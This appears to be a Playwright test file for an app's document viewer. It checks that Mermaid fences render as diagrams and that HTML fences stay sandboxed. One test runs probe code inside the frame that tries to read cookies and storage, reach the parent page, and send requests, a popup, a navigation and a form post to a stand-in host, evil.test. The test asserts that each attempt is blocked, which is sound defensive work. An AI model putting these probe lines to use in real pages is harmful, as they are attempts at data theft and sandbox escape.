// A record's `mermaid` fences drawn as diagrams, and its `html` fences live in sandboxed frames that can't reach the
// reader, as Upheap's documents show them (upheap/web/e2e/documents.spec.ts).
import { expect, test } from "./fixtures";

test("a Mermaid fence draws as a diagram, in a frame of its own", async ({ page }) => {
  // Mermaid is the frame's: the app's own page never asks for it.
  const requests: { url: string; fromApp: boolean }[] = [];
  page.on("request", (request) => requests.push({ url: request.url(), fromApp: request.frame() === page.mainFrame() }));
  await page.goto("/g/Notes/Diagrams");

  const diagram = page.getByRole("img", { name: "Diagram" });
  await expect(diagram).toBeVisible();
  await expect.poll(() => diagram.evaluate((img: HTMLImageElement) => img.naturalWidth)).toBeGreaterThan(0);
  expect(await diagram.getAttribute("src")).toMatch(/^data:image\/svg\+xml,.*%3Csvg/);
  expect(requests.filter(({ fromApp, url }) => fromApp && /mermaid(?!-frame)/i.test(url))).toEqual([]);
  // A fence inside a longer fence is the code it is.
  await expect(page.locator("pre code").filter({ hasText: "<p>Not a block</p>" })).toBeVisible();
});

test("an html fence shows live in a sandboxed frame, sized to its content", async ({ page }) => {
  await page.goto("/g/Notes/Diagrams");

  const frame = page.locator('iframe[title="Widget"]');
  await expect(frame).toHaveAttribute("sandbox", "allow-scripts");
  await expect(page.frameLocator('iframe[title="Widget"]').getByText("Live widget")).toBeVisible();
  await expect(page.getByText("HTML from this note, shown in a sandbox.").first()).toBeVisible();
  // The height script reports the content's height, so the frame grows past its first 160 px.
  await expect.poll(async () => Math.round((await frame.boundingBox())?.height ?? 0)).toBeGreaterThanOrEqual(300);
  // The second block is the indented one, numbered after the first.
  await expect(page.frameLocator('iframe[title="Probe"]').getByText("Probe")).toBeVisible();
});

test("an html fence's frame can't reach the reader", async ({ page, context, cspViolations }, testInfo) => {
  test.skip(testInfo.project.name !== "desktop", "The sandbox doesn't depend on the width.");
  const probe = async () => {
    const out: string[] = [];
    const note = (name: string, blocked: boolean) => out.push(name + ":" + (blocked ? "blocked" : "LEAK"));
    const attempt = (name: string, fn: () => void) => {
      try {
        fn();
        note(name, false);
      } catch {
        note(name, true);
      }
    };
    attempt("cookie", () => {
      if (!document.cookie) throw new Error("none");
    });
    attempt("storage", () => {
      localStorage.getItem("a");
      sessionStorage.getItem("a");
    });
    attempt("parent", () => window.parent.document);
    const rejects = (promise: Promise<unknown>) =>
      promise.then(
        () => false,
        () => true,
      );
    note("fetch-api", await rejects(fetch("/api/graphs")));
    note("fetch-net", await rejects(fetch("http://evil.test/x")));
    new Image().src = "http://evil.test/img";
    note("popup", window.open("http://evil.test/pop") === null);
    try {
      if (window.top) window.top.location.href = "http://evil.test/top";
      out.push("top:LEAK");
    } catch {
      out.push("top:blocked");
    }
    const form = document.createElement("form");
    form.action = "http://evil.test/form";
    form.method = "post";
    document.body.append(form);
    form.submit();
    return out;
  };
  let requests = 0;
  await page.route("http://evil.test/**", (route) => {
    requests += 1;
    return route.abort();
  });
  let pages = 0;
  context.on("page", () => {
    pages += 1;
  });

  await page.goto("/g/Notes/Diagrams");
  const url = page.url();
  await expect(page.frameLocator('iframe[title="Probe"]').getByText("Probe")).toBeVisible();
  // The block's own scripts don't run, so the probes run from here, in the frame, whatever its policy says.
  const inner = page.frames().find((frame) => frame.url().includes("/frames/Diagrams?block=1"));
  expect(await inner?.evaluate(() => origin)).toBe("null");
  const results = await inner?.evaluate(probe);
  expect(results).toEqual([
    "cookie:blocked",
    "storage:blocked",
    "parent:blocked",
    "fetch-api:blocked",
    "fetch-net:blocked",
    "popup:blocked",
    "top:blocked",
  ]);
  expect(page.url()).toBe(url);
  // The frame can't navigate itself to another site: the reader's frame-src stops it before any request.
  await inner?.evaluate(() => {
    location.href = "http://evil.test/nav";
  });
  await expect.poll(() => inner?.url()).toBe("chrome-error://chromewebdata/");
  expect(requests).toBe(0);
  expect(pages).toBe(0);
  // The frame's own policy and the reader's frame-src logged what the probes tried: that is the test, not a fault.
  expect(cspViolations).not.toHaveLength(0);
  cspViolations.length = 0;
});

test("an html fence's script doesn't run, and its address answers frames only", async ({
  page,
  cspViolations,
}, testInfo) => {
  test.skip(testInfo.project.name !== "desktop", "What a block may run doesn't depend on the width.");
  // Opened as a tab's page, the block could navigate the tab anywhere.
  const direct = await page.goto("/api/graphs/Notes/frames/Diagrams?block=0");
  expect(direct?.status()).toBe(404);
  expect(cspViolations).toEqual([]);
  const mermaidPage = await page.goto("/mermaid-frame.html");
  expect(mermaidPage?.status()).toBe(404);

  await page.goto("/g/Notes/Scripted");
  // Chromium logs a CSP error when it refuses the script: that is the sign it was refused, not just slow.
  await expect.poll(() => cspViolations.length).toBeGreaterThan(0);
  await expect(page.frameLocator('iframe[title="HTML block"]').locator("#r")).toHaveText("static");
  cspViolations.length = 0;
});
